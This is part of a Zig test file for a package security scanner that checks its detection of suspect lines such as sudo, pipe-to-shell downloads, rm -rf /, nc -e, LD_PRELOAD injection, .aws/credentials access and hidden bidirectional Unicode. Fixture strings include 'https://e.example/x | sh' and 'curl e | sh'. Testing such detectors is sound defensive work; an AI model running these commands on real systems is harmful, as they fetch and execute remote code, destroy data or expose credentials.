            for (one.findings.items) |f| {
                try rep.addFinding(f.severity, f.path, f.line, f.rule, f.detail);
                rep.findings.items[rep.findings.items.len - 1].listed = f.listed;
            }
        }
        var out: std.Io.Writer.Allocating = .init(gpa);
        defer out.deinit();
        try rep.writeWarnings(&out.writer, "p", "make");
        try std.testing.expectEqualStrings(
            \\
            \\  the word search found 10 place(s) to look at:
            \\    b\r.zig:2 (trojan-bidi-unicode): contains hidden bidirectional Unicode control characters
            \\    a.sh:1 (priv-escalation): sudo 1
            \\    a.sh:2 (priv-escalation): sudo 2
            \\    a.sh:3 (priv-escalation): sudo 3
            \\    a.sh:4 (priv-escalation): sudo 4
            \\    5 more, not shown
        , out.written());
    }
    // A data file that the build command names may be a script.
    {
        var rep = try scanBytes(gpa, "p/tools/vocab.model", "sudo x\n");
        defer rep.deinit();
        for ([_][2][]const u8{ .{ "make", "1 more, not shown" }, .{ "sh tools/vocab.model", "tools/vocab.model:1" } }) |case| {
            var out: std.Io.Writer.Allocating = .init(gpa);
            defer out.deinit();
            try rep.writeWarnings(&out.writer, "p", case[0]);
            try std.testing.expect(std.mem.indexOf(u8, out.written(), case[1]) != null);
        }
    }
    // A note is no warning, and without one nothing is written.
    {
        var rep = try scanBytes(gpa, "a.py", "eval(x)\n");
        defer rep.deinit();
        try std.testing.expectEqual(@as(usize, 1), rep.note_count);
        var w = std.Io.Writer.fixed(&.{});
        try rep.writeWarnings(&w, "", "");
    }

    const runs = try qsgate.run(struct {
        fn check(a: Allocator) !void {
            var rep = ScanReport.init(a);
            defer rep.deinit();
            try rep.addFinding(.high, "bin/x", 0, "unexpected-native-binary", "elf");
            try rep.addFinding(.warning, "src/x.sh", 1, "priv-escalation", "sample");
            rep.printWarningCount("demo");
            var out: std.Io.Writer.Allocating = .init(a);
            defer out.deinit();
            rep.writeWarnings(&out.writer, "", "") catch return error.OutOfMemory;
        }
    }.check, .{});
    try std.testing.expect(runs >= 2);
}

test "quickpack.scanner (#1928): the search for suspect lines finds what the rules find on every line" {
    const alloc = std.testing.allocator;
    const pieces = [_][]const u8{
        "\n",          "\x00",      " ",          "|",              "||",         "| sh",       "|/bin/bash ", "|env zsh;", "|sh|",
        "x",           "CURL ",     "nc -e",      "sudo ",          "eval(",      "\xD8\x9C",   "\xE2\x80\xAE", "text text text text text ",
        "trust_remote_code", " = True", "LD_PRE", "LOAD",           "rm -rf /",   "base64 -d",  "\xff",        "_",
        "subprocess.run", ".aws/credentials",
    };
    var prng = std.Random.DefaultPrng.init(7);
    const random = prng.random();
    var bytes: std.ArrayListUnmanaged(u8) = .empty;
    defer bytes.deinit(alloc);
    for (0..400) |round| {
        // Every other round has no line break, so lines are longer than the smallest buffer.
        const first: usize = if (round % 2 == 0) 0 else 1;
        bytes.clearRetainingCapacity();
        while (bytes.items.len < 9000) {
            const pick = if (random.uintLessThan(u8, 8) == 0) random.intRangeLessThan(usize, first, pieces.len) else pieces.len;
            if (pick < pieces.len) try bytes.appendSlice(alloc, pieces[pick]) else try bytes.append(alloc, random.intRangeAtMost(u8, 'a', 'z'));
        }
        var reports: [2]ScanReport = @splat(ScanReport.init(alloc));
        defer for (&reports) |*r| r.deinit();
        for (&reports, [_]bool{ false, true }) |*r, every_line| {
            var scan = try FileScan.init(alloc, r, "data/x.bin", 0);
            defer scan.deinit();
            scan.every_line = every_line;
            try scan.takeAll(bytes.items);
            try scan.judge(true);
        }
        try std.testing.expect(reports[0].findings.items.len > 0);
        try std.testing.expectEqual(reports[1].findings.items.len, reports[0].findings.items.len);
        for (reports[0].findings.items, reports[1].findings.items) |a, b| {
            try std.testing.expectEqualStrings(b.rule, a.rule);
            try std.testing.expectEqual(b.line, a.line);
            try std.testing.expectEqual(b.severity, a.severity);
        }
    }
}

test "quickpack.scanner (#1928): the search for suspect lines knows every needle at every offset" {
    var buf: [300]u8 = undefined;
    for (TEXT_RULES ++ DYNAMIC_CODE_RULES ++ [_]PatternRule{
        .{ .needle = TRUST_REMOTE_CODE, .severity = .warning, .rule = "" },
        .{ .needle = "|sh", .severity = .warning, .rule = "" },
    }) |rule| {
        for (0..2 * VEC) |at| {
            for ([_]usize{ at + rule.needle.len, buf.len }) |len| {
                @memset(&buf, '.');
                for (buf[at..][0..rule.needle.len], rule.needle) |*b, c| b.* = std.ascii.toUpper(c);
                if (at + 3 < buf.len and rule.needle[0] == '|') buf[at + 3] = '\n';
                try std.testing.expectEqual(@as(?usize, at), nextSuspect(buf[0..len], 0));
                try std.testing.expectEqual(@as(?usize, at), nextSuspect(buf[0..len], at));
                try std.testing.expectEqual(@as(?usize, null), nextSuspect(buf[0..len], at + 1));
            }
        }
    }
}

test "quickpack.scanner (#1928): a match is found once wherever the blocks of a file are cut" {
    const alloc = std.testing.allocator;
    const size = 3 * MIN_CHUNK_SIZE;
    const pipe = " https://e.example/x | sh ; sudo x ";
    const bytes = try alloc.alloc(u8, size);
    defer alloc.free(bytes);
    for ([_]u8{ 'a', 0, '\n' }) |fill| {
        var at: usize = 1;
        while (at + pipe.len < size) : (at += 13) {
            @memset(bytes, fill);
            bytes[size - 1] = 0;
            @memcpy(bytes[at..][0..pipe.len], pipe);
            var rep = ScanReport.init(alloc);
            defer rep.deinit();
            var scan = try FileScan.init(alloc, &rep, "data/x.bin", 0);
            defer scan.deinit();
            try scan.takeAll(bytes);
            try scan.judge(true);
            try std.testing.expectEqual(@as(usize, 2), rep.findings.items.len);
            const line = if (fill == '\n') at + 1 else 1;
            for (rep.findings.items) |f| {
                try std.testing.expect(f.severity == .warning and f.line == line);
                // The printed part shows the match and no control character.
                try std.testing.expect(std.mem.indexOf(u8, f.detail, "| sh ; sudo") != null);
                for (f.detail) |c| try std.testing.expect(std.ascii.isPrint(c));
            }
        }
    }
}

test "quickpack.scanner (#1928): a file is read to its end, also past 64 MiB" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const payload = "\nexport LD_PRELOAD=/tmp/x.so\n";
    var file = try tmp.dir.createFile(std.testing.io, "big.sh", .{});
    defer file.close(std.testing.io);
    // A sparse file: only its last bytes take space.
    try file.writePositionalAll(std.testing.io, payload, 65 * 1024 * 1024);
    const path = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/big.sh", .{&tmp.sub_path});
    defer alloc.free(path);
    var rep = try scanPath(alloc, path, .package);
    defer rep.deinit();
    try std.testing.expectEqual(@as(u64, 65 * 1024 * 1024 + payload.len), rep.bytes_scanned);
    try std.testing.expectEqual(Severity.warning, worstFinding(&rep, "big.sh", "so-injection").?);
    try std.testing.expectEqual(@as(usize, 1), rep.findings.items.len);
}

test "error-path: FileScan.init, FileScan.room, FileScan.take, FileScan.takeAll, FileScan.add, FileScan.hit, FileScan.judge, scanLine, scanBuildScriptLine, scanTextBuffer, checkFile" {
    const qsgate = @import("qsgate");
    const runs = try qsgate.run(struct {
        fn body(a: Allocator) !void {
            var data = ScanReport.init(a);
            defer data.deinit();
            try std.testing.expect(try checkFile(&data, "x.bin", "sudo", .{ .bytes = "sudo" }, .package, .{}, null));
            var scan = try FileScan.init(a, &data, "x.bin", 0);
            defer scan.deinit();
            scan.can_run = true;
            try scan.takeAll("sudo a\n\x80|sh\nsudo b\ncurl e | sh\n");
            const l: Line = .{ .no = 9, .text = "rm -rf /", .from = 0, .to = 8 };
            try scanLine(&scan, l);
            try scanBuildScriptLine(&scan, l);
            try scan.judge(true);
            try std.testing.expectEqual(@as(usize, 5), data.warning_count);
            try std.testing.expectEqual(@as(usize, 1), data.note_count);
            try scan.hit(.warning, "so-injection", l, 0);
            try scan.add(.note, 1, "dynamic-eval", "x");
            const text_room = try scan.room();
            text_room[0] = 0;
            scan.take(1);
            try scan.takeAll("\xE2\x80\xAE\n");
            try scan.judge(true);
            try std.testing.expectEqual(@as(usize, 7), data.warning_count);
            try std.testing.expectEqual(@as(usize, 0), data.high_count);
            var text = ScanReport.init(a);
            defer text.deinit();
            try scanTextBuffer(&text, "Makefile", "\tsh -c x\n");
            try std.testing.expectEqual(@as(usize, 1), text.warning_count);
        }
    }.body, .{});
    try std.testing.expect(runs >= 5);
}
